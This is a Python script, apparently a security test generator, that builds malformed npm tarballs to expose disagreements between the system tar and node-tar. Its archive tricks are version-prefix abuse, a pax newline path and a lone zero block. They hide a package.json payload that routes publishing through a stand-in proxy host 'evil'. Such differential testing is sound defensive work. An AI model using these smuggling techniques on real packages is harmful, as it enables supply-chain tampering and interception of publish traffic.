# OTSK-630: tarballs built byte by byte, where the system tar and npm's bundled
# node-tar disagree about what the archive holds. Usage: <this> <output-dir>.
# good.tgz        control: one well-formed package/package.json
# version.tgz     a ustar version other than "00": node-tar ignores the prefix
# paxnl.tgz       a pax path record with an embedded newline
# zero.tgz        a lone zero block, then another entry
# signed.tgz      a checksum computed over signed bytes (no divergence measured
#                 between the two parsers; kept as a control that stays accepted)
import gzip, io, struct, sys

def header(name, size, typeflag=b"0", prefix=b"", version=b"00", signed=False, magic=b"ustar\0"):
    h = bytearray(512)
    h[0:len(name)] = name
    h[100:108] = b"0000644\0"
    h[108:116] = b"0000000\0"
    h[116:124] = b"0000000\0"
    h[124:136] = ("%011o" % size).encode() + b"\0"
    h[136:148] = b"00000000000\0"
    h[148:156] = b"        "
    h[156:157] = typeflag
    h[257:263] = magic
    h[263:265] = version
    h[345:345 + len(prefix)] = prefix
    if signed:
        total = sum(b if b < 128 else b - 256 for b in h)
    else:
        total = sum(h)
    h[148:156] = ("%06o" % (total & 0o777777)).encode() + b"\0 "
    return bytes(h)

def pad(data):
    return data + b"\0" * (-len(data) % 512)

def entry(name, content, **kw):
    return header(name, len(content), **kw) + pad(content)

def pax(records):
    body = b""
    for k, v in records:
        rec = k + b"=" + v + b"\n"
        n = len(rec) + 2
        while len(str(n)) + 1 + len(rec) != n:
            n = len(str(n)) + 1 + len(rec)
        body += str(n).encode() + b" " + rec
    return entry(b"PaxHeader", body, typeflag=b"x")

END = b"\0" * 1024
GOOD = b'{"name":"@opum-ai/tasks-linux-x64","version":"1.0.0"}'
EVIL = b'{"name":"@opum-ai/tasks-linux-x64","version":"1.0.0","publishConfig":{"https-proxy":"http://evil:1"}}'

def out(path, blob):
    with open(path, "wb") as f:
        f.write(gzip.compress(blob, mtime=0))

d = sys.argv[1]
out(d + "/good.tgz", entry(b"package/package.json", GOOD) + END)
# signed checksum
out(d + "/signed.tgz", entry(b"package/package.json", GOOD, signed=True) + END)
# version other than 00 (prefix honoured only under 00)
out(d + "/version.tgz", entry(b"package.json", EVIL, prefix=b"other", version=b"01") + entry(b"package/package.json", GOOD) + END)
# pax path with embedded newline
out(d + "/paxnl.tgz", pax([(b"path", b"package/x\npackage.json")]) + entry(b"package/a", EVIL) + entry(b"package/package.json", GOOD) + END)
# lone zero block then an entry
out(d + "/zero.tgz", entry(b"package/package.json", GOOD) + b"\0" * 512 + entry(b"other/package.json", EVIL) + END)
